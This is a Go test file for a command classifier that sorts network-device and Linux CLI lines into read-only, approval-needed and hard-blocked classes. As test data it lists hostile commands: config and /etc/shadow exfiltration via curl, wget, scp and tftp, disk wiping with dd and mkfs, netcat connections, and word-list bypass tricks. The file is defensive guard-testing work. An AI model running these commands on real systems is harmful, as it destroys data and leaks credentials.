package cliguard

import (
	"encoding/json"
	"errors"
	"strings"
	"testing"
)

type lineCase struct {
	cmd    string
	class  Class
	reason Reason
}

func checkLines(t *testing.T, p Platform, cases []lineCase) {
	t.Helper()
	for _, c := range cases {
		class, verdicts, err := Classify(p, []string{c.cmd})
		if err != nil {
			t.Errorf("%s %q: error %v", p, c.cmd, err)
			continue
		}
		if class != c.class || verdicts[0].Class != c.class || verdicts[0].Reason != c.reason {
			t.Errorf("%s %q = %s/%s (%q), want %s %q", p, c.cmd, class, verdicts[0].Class, verdicts[0].Reason, c.class, c.reason)
		}
	}
}

func TestClassifyIOS(t *testing.T) {
	for _, p := range []Platform{IOS, NXOS} {
		checkLines(t, p, []lineCase{
			{"show running-config", ReadOnly, ""},
			{"sh run", ReadOnly, ""},
			{"SH IP INT BRIEF", ReadOnly, ""},
			{"  show   version  ", ReadOnly, ""},
			{"show", ReadOnly, ""},
			{"show reload", ReadOnly, ""},
			{"show ipv6 route 2001:db8::/32", ReadOnly, ""},
			{"traceroute 10.0.0.1", ReadOnly, ""},
			{"dir", ReadOnly, ""},
			{"dir flash:", ReadOnly, ""},

			{"sho run", ReadOnly, ""},
			// A one-letter word that could abbreviate a hard command is hard.
			{"s run", Hard, ReasonErase},
			{"r", Hard, ReasonReload},
			{"conf t", Approval, ReasonConfigMode},
			{"configure terminal", Approval, ReasonConfigMode},
			{"do show run", Approval, ReasonConfigMode},
			{"wr", Approval, ReasonSaveOrCopy},
			{"write memory", Approval, ReasonSaveOrCopy},
			{"copy running-config startup-config", Approval, ReasonSaveOrCopy},
			{"copy tftp://10.0.0.9/new.cfg running-config", Approval, ReasonSaveOrCopy},
			{"copy flash:a.bin usbflash0:a.bin", Approval, ReasonSaveOrCopy},
			{"clear counters", Approval, ReasonClear},
			{"clear ip arp", Approval, ReasonClear},
			{"debug ip packet", Approval, ReasonDebug},
			{"undebug all", Approval, ReasonDebug},
			{"tclsh", Approval, ReasonDebug},
			{"enable", Approval, ReasonPrivilege},
			{"disable", Approval, ReasonPrivilege},
			{"ssh -l admin 10.0.0.3", Approval, ReasonPivot},
			{"telnet 10.0.0.3", Approval, ReasonPivot},
			{"show run | include secret", Approval, ReasonDevicePipe},
			{"show run > flash:x", Approval, ReasonDevicePipe},
			{"show clock; reload", Hard, ReasonReload},
			{"show clock & x", Approval, ReasonDevicePipe},
			{"show `x`", Approval, ReasonDevicePipe},
			{"show $(x)", Approval, ReasonDevicePipe},
			{"more flash:config.text", Approval, ReasonFileRead},
			{"show file information flash:x", Approval, ReasonFileRead},
			{"show flash:config.text", Approval, ReasonFileRead},
			{"show nvram:startup-config", Approval, ReasonFileRead},
			{"show crypto isakmp key", Approval, ReasonSecretShow},
			{"sh cry isa k", Approval, ReasonSecretShow},
			{"show snmp community", Approval, ReasonSecretShow},
			{"show snmp user", Approval, ReasonSecretShow},
			{"show tech-support", Approval, ReasonSecretShow},
			{"sh tech", Approval, ReasonSecretShow},
			{"ping", Approval, ReasonInteractive},
			{"traceroute", Approval, ReasonInteractive},
			{"terminal length 0", Approval, ReasonTerminal},
			{"term mon", Approval, ReasonTerminal},
			{"dir flash: /recursive", Approval, ReasonArguments},
			{"frobnicate", Approval, ReasonUnknownCommand},
			{"setup", Approval, ReasonUnknownCommand},

			{"reload", Hard, ReasonReload},
			{"rel", Hard, ReasonReload},
			{"reload in 10", Hard, ReasonReload},
			{"do reload", Hard, ReasonReload},
			{"boot system flash:x.bin", Hard, ReasonReload},
			{"write erase", Hard, ReasonErase},
			{"wr er", Hard, ReasonErase},
			{"erase startup-config", Hard, ReasonErase},
			{"erase nvram:", Hard, ReasonErase},
			{"format flash:", Hard, ReasonErase},
			{"delete flash:c2960-lanbase.bin", Hard, ReasonErase},
			{"del /force flash:vlan.dat", Hard, ReasonErase},
			{"squeeze flash:", Hard, ReasonErase},
			{"copy running-config tftp://10.0.0.9/r.cfg", Hard, ReasonNetworkCopy},
			{"copy /noverify startup-config ftp:", Hard, ReasonNetworkCopy},
			{"copy flash:x scp://u@10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"cop run http://10.0.0.9/r", Hard, ReasonNetworkCopy},
			{"archive config", Approval, ReasonSaveOrCopy},
			{"show run | redirect tftp://10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"path tftp://10.0.0.9/$h", Hard, ReasonNetworkCopy},
		})
	}
	checkLines(t, IOS, []lineCase{
		{"ping 10.0.0.1", ReadOnly, ""},
		{"ping 10.0.0.1 repeat 10", ReadOnly, ""},
		{"ping 10.0.0.1 repeat 5 source Vlan10", ReadOnly, ""},
		{"ping vrf MGMT 10.0.0.1", ReadOnly, ""},
		{"ping ip gw.example.net", ReadOnly, ""},
		{"ping 10.0.0.1 repeat 11", Approval, ReasonArguments},
		{"ping 10.0.0.1 repeat 100000", Approval, ReasonArguments},
		{"ping 10.0.0.1 size 18000", Approval, ReasonArguments},
		{"ping 10.0.0.1 repeat", Approval, ReasonArguments},
		{"pi 10.0.0.1", Approval, ReasonUnknownCommand},
		{"traceroute vrf MGMT 10.0.0.1", ReadOnly, ""},
	})
	checkLines(t, NXOS, []lineCase{
		{"ping 10.0.0.1 count 5 vrf management", ReadOnly, ""},
		{"ping 10.0.0.1 count 50", Approval, ReasonArguments},
	})
}

func TestClassifyAruba(t *testing.T) {
	for _, p := range []Platform{ArubaOSSwitch, AOSCX} {
		checkLines(t, p, []lineCase{
			{"show running-config", ReadOnly, ""},
			{"sh vlan", ReadOnly, ""},
			{"ping 10.0.0.1", ReadOnly, ""},
			{"ping 10.0.0.1 repetitions 5", ReadOnly, ""},
			{"ping 10.0.0.1 repetitions 20", Approval, ReasonArguments},
			{"traceroute 10.0.0.1", ReadOnly, ""},
			{"show tech", Approval, ReasonSecretShow},
			{"config", Approval, ReasonConfigMode},
			{"conf t", Approval, ReasonConfigMode},
			{"write memory", Approval, ReasonSaveOrCopy},
			{"dir", Approval, ReasonUnknownCommand},
			{"boot system flash primary", Hard, ReasonReload},
			{"reload", Hard, ReasonReload},
			{"erase startup-config", Hard, ReasonErase},
			{"erase all zeroize", Hard, ReasonErase},
			{"zeroize", Hard, ReasonErase},
			{"copy running-config tftp 10.0.0.9 r.cfg", Hard, ReasonNetworkCopy},
			{"copy startup-config sftp user@10.0.0.9 r.cfg", Hard, ReasonNetworkCopy},
			{"copy tftp startup-config 10.0.0.9 r.cfg", Approval, ReasonSaveOrCopy},
			{"copy running-config startup-config", Approval, ReasonSaveOrCopy},
		})
	}
	checkLines(t, AOSCX, []lineCase{
		{"ping 10.0.0.1 repetitions 3 vrf mgmt", ReadOnly, ""},
		{"traceroute 10.0.0.1 vrf mgmt", ReadOnly, ""},
	})
}

func TestClassifyComware(t *testing.T) {
	checkLines(t, Comware, []lineCase{
		{"display current-configuration", ReadOnly, ""},
		{"dis cur", ReadOnly, ""},
		{"display interface brief", ReadOnly, ""},
		{"ping 10.0.0.1", ReadOnly, ""},
		{"ping -c 5 -a 10.0.0.2 10.0.0.1", ReadOnly, ""},
		{"ping -c 50 10.0.0.1", Approval, ReasonArguments},
		{"tracert 10.0.0.1", ReadOnly, ""},
		{"show run", Approval, ReasonUnknownCommand},
		{"di cur", Approval, ReasonPrivilege},
		{"display diagnostic-information", Approval, ReasonSecretShow},
		{"display flash:/startup.cfg", Approval, ReasonFileRead},
		{"more startup.cfg", Approval, ReasonFileRead},
		{"system-view", Approval, ReasonConfigMode},
		{"sys", Approval, ReasonConfigMode},
		{"save", Approval, ReasonSaveOrCopy},
		{"reset counters interface", Approval, ReasonClear},
		{"reboot", Hard, ReasonReload},
		{"reset saved-configuration", Hard, ReasonErase},
		{"delete /unreserved flash:/x.ipe", Hard, ReasonErase},
		{"reset recycle-bin", Hard, ReasonErase},
		{"tftp 10.0.0.9 put startup.cfg", Hard, ReasonNetworkCopy},
		{"ftp 10.0.0.9", Hard, ReasonNetworkCopy},
		{"scp 10.0.0.9 put startup.cfg", Hard, ReasonNetworkCopy},
	})
}

func TestClassifyLinux(t *testing.T) {
	checkLines(t, Linux, []lineCase{
		{"uptime", ReadOnly, ""},
		{"uname -a", ReadOnly, ""},
		{"hostname", ReadOnly, ""},
		{"ip a", ReadOnly, ""},
		{"ip -br addr show", ReadOnly, ""},
		{"ip route", ReadOnly, ""},
		{"ip neigh show", ReadOnly, ""},
		{"ss -tuln", ReadOnly, ""},
		{"df -h", ReadOnly, ""},
		{"free -m", ReadOnly, ""},
		{"ping -c 4 10.0.0.1", ReadOnly, ""},
		{"traceroute 10.0.0.1", ReadOnly, ""},
		{"systemctl status ssh.service --no-pager", ReadOnly, ""},
		{"journalctl -n 500 -u relais-agent --no-pager", ReadOnly, ""},
		{"  uptime  ", ReadOnly, ""},

		{"Uptime", Approval, ReasonUnknownCommand},
		{"hostname evil", Approval, ReasonUnknownCommand},
		{"ip addr add 10.0.0.5/24 dev eth0", Approval, ReasonUnknownCommand},
		{"ping 10.0.0.1", Approval, ReasonArguments},
		{"ping -c 11 10.0.0.1", Approval, ReasonArguments},
		{"journalctl -n 501 -u x --no-pager", Approval, ReasonArguments},
		{"journalctl -n 5 -u x", Approval, ReasonArguments},
		{"systemctl status ssh", Approval, ReasonArguments},
		{"systemctl restart ssh", Approval, ReasonUnknownCommand},
		{"cat /etc/shadow", Approval, ReasonFileRead},
		{"ssh 10.0.0.3", Approval, ReasonPivot},
		{"ls -la /etc", Approval, ReasonUnknownCommand},
		{"find /etc -name x", Approval, ReasonUnknownCommand},
		{"sed -n 1p /etc/hosts", Approval, ReasonUnknownCommand},

		// Shell syntax: never modelled, always hard.
		{"uptime; id", Hard, ReasonShellSyntax},
		{"uptime && id", Hard, ReasonShellSyntax},
		{"echo $(id)", Hard, ReasonShellSyntax},
		{"echo `id`", Hard, ReasonShellSyntax},
		{"echo $HOME", Hard, ReasonShellSyntax},
		{"ls *", Hard, ReasonShellSyntax},
		{"ls ?", Hard, ReasonShellSyntax},
		{"ls [a]", Hard, ReasonShellSyntax},
		{"echo {a,b}", Hard, ReasonShellSyntax},
		{"cat <x", Hard, ReasonShellSyntax},
		{"id >x", Hard, ReasonShellSyntax},
		{"echo 'x'", Hard, ReasonShellSyntax},
		{`echo "x"`, Hard, ReasonShellSyntax},
		{`echo \x`, Hard, ReasonShellSyntax},
		{"X=1 id", Hard, ReasonShellSyntax},
		{"LD_PRELOAD=/x.so uptime", Hard, ReasonShellSyntax},

		// Wrappers, shells, interpreters, editors: hard.
		{"sudo -i", Hard, ReasonShell},
		{"su -", Hard, ReasonShell},
		{"sh -c id", Hard, ReasonShell},
		{"/bin/bash", Hard, ReasonShell},
		{"busybox ls", Hard, ReasonShell},
		{"env id", Hard, ReasonShell},
		{"xargs id", Hard, ReasonShell},
		{"eval id", Hard, ReasonShell},
		{"exec id", Hard, ReasonShell},
		{"nohup id", Hard, ReasonShell},
		{"timeout 5 id", Hard, ReasonShell},
		{"watch id", Hard, ReasonShell},
		{"find / -exec id", Hard, ReasonShell},
		{"find /tmp -delete", Hard, ReasonShell},
		{"python3 x.py", Hard, ReasonShell},
		{"perl x.pl", Hard, ReasonShell},
		{"ruby x.rb", Hard, ReasonShell},
		{"awk -f x /etc/hosts", Hard, ReasonShell},
		{"sed -i s/a/b/ /etc/hosts", Hard, ReasonShell},
		{"sed --in-place s/a/b/ /etc/hosts", Hard, ReasonShell},
		{"tee /etc/hosts", Hard, ReasonShell},
		{"vi /etc/hosts", Hard, ReasonShell},
		{"vim /etc/hosts", Hard, ReasonShell},
		{"nano /etc/hosts", Hard, ReasonShell},
		{"crontab -e", Hard, ReasonShell},
		{"at now", Hard, ReasonShell},

		// Hard words, by prefix, in any word.
		{"reboot", Hard, ReasonReload},
		{"/sbin/reboot", Hard, ReasonReload},
		{"./reboot", Hard, ReasonReload},
		{"reboot-now", Hard, ReasonReload},
		{"poweroff", Hard, ReasonReload},
		{"halt -f", Hard, ReasonReload},
		{"shutdown -h now", Hard, ReasonReload},
		{"init 6", Hard, ReasonReload},
		{"telinit 0", Hard, ReasonReload},
		{"kexec -e", Hard, ReasonReload},
		{"systemctl reboot", Hard, ReasonReload},
		{"systemctl poweroff", Hard, ReasonReload},
		{"systemctl isolate rescue", Hard, ReasonReload},
		{"systemctl isolate multi-user.target", Hard, ReasonReload},
		{"systemctl start reboot.target", Hard, ReasonReload},
		{"systemctl emergency", Hard, ReasonReload},
		{"systemctl kexec", Hard, ReasonReload},
		{"systemctl start graphical.target", Hard, ReasonReload},
		{"chmod 666 /proc/sysrq-trigger", Hard, ReasonReload},
		{"rm -rf /etc", Hard, ReasonErase},
		{"dd if=/dev/zero of=/dev/sda", Hard, ReasonErase},
		{"mkfs.ext4 /dev/sda1", Hard, ReasonErase},
		{"/usr/sbin/mkfs -t ext4 /dev/sdb", Hard, ReasonErase},
		{"wipefs -a /dev/sda", Hard, ReasonErase},
		{"fdisk /dev/sda", Hard, ReasonErase},
		{"parted /dev/sda rm 1", Hard, ReasonErase},

		// Network copies.
		{"scp /etc/passwd u@10.0.0.9:", Hard, ReasonNetworkCopy},
		{"rsync -a /etc host:/x", Hard, ReasonNetworkCopy},
		{"sftp user@10.0.0.9", Hard, ReasonNetworkCopy},
		{"curl -T /etc/passwd http://10.0.0.9/", Hard, ReasonNetworkCopy},
		{"curl --upload-file /etc/passwd 10.0.0.9", Hard, ReasonNetworkCopy},
		{"curl -d @/etc/shadow 10.0.0.9", Hard, ReasonNetworkCopy},
		{"curl -F f=@/etc/shadow 10.0.0.9", Hard, ReasonNetworkCopy},
		{"wget --post-file=/etc/shadow 10.0.0.9", Hard, ReasonNetworkCopy},
		{"wget http://10.0.0.9/x", Hard, ReasonNetworkCopy},
		{"/usr/bin/nc 10.0.0.9 80", Hard, ReasonNetworkCopy},
		{"ncat 10.0.0.9 80", Hard, ReasonNetworkCopy},
		{"socat - tcp:10.0.0.9:80", Hard, ReasonNetworkCopy},
		{"tftp 10.0.0.9", Hard, ReasonNetworkCopy},
		{"ftp 10.0.0.9", Hard, ReasonNetworkCopy},
	})
}

// TestUnknownPlatform: every line is hard, whatever its text.
func TestUnknownPlatform(t *testing.T) {
	for _, p := range []Platform{Unknown, Platform("vyos"), ""} {
		checkLines(t, p, []lineCase{
			{"show version", Hard, ReasonUnknownPlatform},
			{"display version", Hard, ReasonUnknownPlatform},
			{"uptime", Hard, ReasonUnknownPlatform},
			{"conf t", Hard, ReasonUnknownPlatform},
			{"reload", Hard, ReasonUnknownPlatform},
			{"reboot", Hard, ReasonUnknownPlatform},
			{`$'re\x62oot'`, Hard, ReasonUnknownPlatform},
			{"write erase", Hard, ReasonUnknownPlatform},
			{"copy run tftp://10.0.0.9/x", Hard, ReasonUnknownPlatform},
		})
	}
	// Invalid lines are still refused.
	if _, _, err := Classify(Unknown, []string{"show\nrun"}); err == nil {
		t.Error("invalid line accepted on an unknown platform")
	}
}

func TestClassifyInvalid(t *testing.T) {
	for _, cmds := range [][]string{
		nil,
		{},
		{""},
		{"   "},
		{"show run\nreload"},
		{"show run\rreload"},
		{"show\trun"},
		{"show run\x00"},
		{"show run\x1b[0m"},
		{"show run\x7f"},
		{"show ruп"},       // Cyrillic homoglyph
		{"show run ‮"},     // bidirectional override
		{"show run brief"}, // no-break space
		{strings.Repeat("a", MaxCommandLen+1)},
		make([]string, MaxCommands+1),
	} {
		if len(cmds) == MaxCommands+1 {
			for i := range cmds {
				cmds[i] = "show clock"
			}
		}
		_, _, err := Classify(IOS, cmds)
		var inv *InvalidError
		if !errors.As(err, &inv) {
			t.Errorf("Classify(%q): error %v, want an InvalidError", cmds, err)
		}
	}
	// The error names the faulty line, 1-based, without repeating it.
	_, _, err := Classify(IOS, []string{"show clock", "show run\x00secret"})
	var inv *InvalidError
	if !errors.As(err, &inv) || inv.Line != 2 || strings.Contains(err.Error(), "secret") {
		t.Errorf("error %v", err)
	}
	if _, _, err := Classify(IOS, []string{strings.Repeat("a", MaxCommandLen)}); err != nil {
		t.Errorf("a line of exactly MaxCommandLen: %v", err)
	}
}

// TestClassifyBatch: the class of a batch is that of its most dangerous
// line; each line keeps its own verdict, numbered from 1.
func TestClassifyBatch(t *testing.T) {
	class, v, err := Classify(IOS, []string{"show clock", "show version"})
	if err != nil || class != ReadOnly || len(v) != 2 || v[1].Line != 2 {
		t.Fatalf("read-only batch: %s %+v %v", class, v, err)
	}
	class, v, err = Classify(IOS, []string{"show clock", "conf t", "interface gi1/0/1", "description x", "end"})
	if err != nil || class != Approval || v[0].Class != ReadOnly || v[1].Reason != ReasonConfigMode {
		t.Fatalf("mixed batch: %s %+v %v", class, v, err)
	}
	class, v, err = Classify(IOS, []string{"show clock", "conf t", "end", "reload"})
	if err != nil || class != Hard || v[3].Class != Hard || v[1].Class != Approval {
		t.Fatalf("hard batch: %s %+v %v", class, v, err)
	}
	// Lines inside a configuration are judged like any line: "boot" stays
	// hard, a plain configuration line needs approval.
	_, v, _ = Classify(IOS, []string{"conf t", "boot system flash:x.bin", "hostname sw1"})
	if v[1].Class != Hard || v[2].Class != Approval {
		t.Fatalf("configuration lines: %+v", v)
	}
}

func TestVerdictJSON(t *testing.T) {
	_, v, _ := Classify(IOS, []string{"show clock", "reload"})
	b, err := json.Marshal(v)
	if err != nil {
		t.Fatal(err)
	}
	if string(b) != `[{"line":1,"class":"read_only"},{"line":2,"class":"hard","reason":"reload"}]` {
		t.Fatalf("JSON %s", b)
	}
	var back []Verdict
	if err := json.Unmarshal(b, &back); err != nil || back[1].Class != Hard {
		t.Fatalf("back %+v %v", back, err)
	}
	if err := json.Unmarshal([]byte(`[{"line":1,"class":"bogus"}]`), &back); err == nil {
		t.Fatal("unknown class accepted")
	}
	if ReadOnly.String() != "read_only" || Approval.String() != "approval" || Hard.String() != "hard" {
		t.Fatal("class names")
	}
}

// TestHardNotDowngraded: spelling, paths, escapes, wrappers and chaining
// never take a hard command down to approval.
func TestHardNotDowngraded(t *testing.T) {
	// Linux: every bypass of a word list fails on the shell syntax.
	checkLines(t, Linux, []lineCase{
		{`re\boot`, Hard, ReasonShellSyntax},
		{`r"e"boot`, Hard, ReasonShellSyntax},
		{`'reboot'`, Hard, ReasonShellSyntax},
		{`$'re\x62oot'`, Hard, ReasonShellSyntax},
		{"/sbin/reb*t", Hard, ReasonShellSyntax},
		{"/sbin/reb??t", Hard, ReasonShellSyntax},
		{"/sbin/re[b]oot", Hard, ReasonShellSyntax},
		{"echo reboot | sh", Hard, ReasonShellSyntax},
		{"uptime;reboot", Hard, ReasonShellSyntax},
		{"echo b > /proc/sysrq-trigger", Hard, ReasonShellSyntax},
		{"$CMD now", Hard, ReasonShellSyntax},
		{"cat <(id)", Hard, ReasonShellSyntax},
		{"sudo /sbin/shutdown -r now", Hard, ReasonReload},
		{"/usr/bin/env reboot", Hard, ReasonReload},
		{"systemctl isolate reboot.target", Hard, ReasonReload},
		{"uptime", ReadOnly, ""},
	})
	for _, p := range []Platform{IOS, NXOS, ArubaOSSwitch, AOSCX, Comware} {
		checkLines(t, p, []lineCase{
			{"do reload", Hard, ReasonReload},
			{"  do   do  reload  ", Hard, ReasonReload},
			{"REL", Hard, ReasonReload},
			{"Reload In 5", Hard, ReasonReload},
			{"wr  er", Hard, ReasonErase},
			{"WRITE ERASE", Hard, ReasonErase},
			{"do wr er", Hard, ReasonErase},
			{"wr net", Hard, ReasonNetworkCopy},
			{"write network", Hard, ReasonNetworkCopy},
			{"copy run tftp:", Hard, ReasonNetworkCopy},
			{"copy run tftp", Hard, ReasonNetworkCopy},
			{"COPY RUN TFTP://10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"copy startup-config scp://u@10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"do copy run ftp:", Hard, ReasonNetworkCopy},
			{"copy /erase tftp: flash:", Hard, ReasonErase},
			{"archive upload-sw flash:x", Hard, ReasonNetworkCopy},
			{"arch up", Hard, ReasonNetworkCopy},
			{"archive download-sw tftp://10.0.0.9/x.tar", Hard, ReasonReload},
			{"install add file flash:x.bin activate commit", Hard, ReasonReload},
			{"more flash:x | redirect tftp://10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"show run | redirect tftp://10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"show run | tee ftp://10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"show run | append scp://u@10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"sh run | red http://10.0.0.9/x", Hard, ReasonNetworkCopy},
			{"configure replace tftp://10.0.0.9/x", Hard, ReasonNetworkCopy},
		})
		// A tab is never a separator the guard could miss: refused.
		if _, _, err := Classify(p, []string{"wr\ter"}); err == nil {
			t.Errorf("%s: tab accepted", p)
		}
	}
}
